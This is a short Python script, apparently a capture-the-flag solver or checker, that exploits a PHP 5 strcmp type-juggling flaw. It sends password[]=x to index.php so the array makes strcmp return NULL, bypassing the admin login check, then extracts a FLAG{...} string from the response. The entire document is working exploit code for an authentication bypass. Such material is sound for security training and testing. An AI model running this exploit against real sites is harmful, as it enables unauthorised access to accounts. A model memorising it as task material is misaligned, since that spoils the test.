import sys, re, urllib.request
base = sys.argv[1].rstrip('/')
# strcmp(array, string) returns NULL in PHP 5; NULL == 0 passes the check
body = urllib.request.urlopen(base + '/index.php?username=admin&password[]=x').read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', body)
if m:
    print(m.group(0)); sys.exit(0)
sys.exit(1)
